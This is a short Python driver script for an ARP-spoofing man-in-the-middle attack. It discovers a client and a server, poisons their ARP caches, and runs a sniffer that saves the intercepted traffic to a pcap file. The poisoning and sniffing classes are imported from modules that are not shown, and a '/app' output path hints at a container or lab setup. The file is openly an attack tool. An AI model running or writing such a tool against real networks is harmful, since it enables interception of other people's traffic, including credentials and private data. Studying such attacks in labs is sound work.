from time import sleep
from poisoner import ArpPoisoner
from sniffer import TrafficSniffer

def main():
    poisoner = ArpPoisoner()

    print("[*] Phase 1: Discovering client and server via ARP...")
    client_ip, server_ip = poisoner.discover_targets()
    print(f"[+] Targets locked: Client={client_ip}, Server={server_ip}")

    print("[*] Phase 2: Starting ARP poisoning...")
    poisoner.start(interval=5)

    print("[*] Phase 3: Triggering passive sniffer & persistence...")
    sniffer = TrafficSniffer(client_ip, server_ip, output_path="/app/records/data.pcap")
    sniffer.start()

    print("[+] MitM active (IP forwarding handled by kernel sysctls). Press Ctrl+C to stop.")
    try:
        while True:
            sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Shutting down...")
        sniffer.stop()
        poisoner.stop()
        print("[+] Capture saved and ARP tables restored.")

if __name__ == "__main__":
    main()
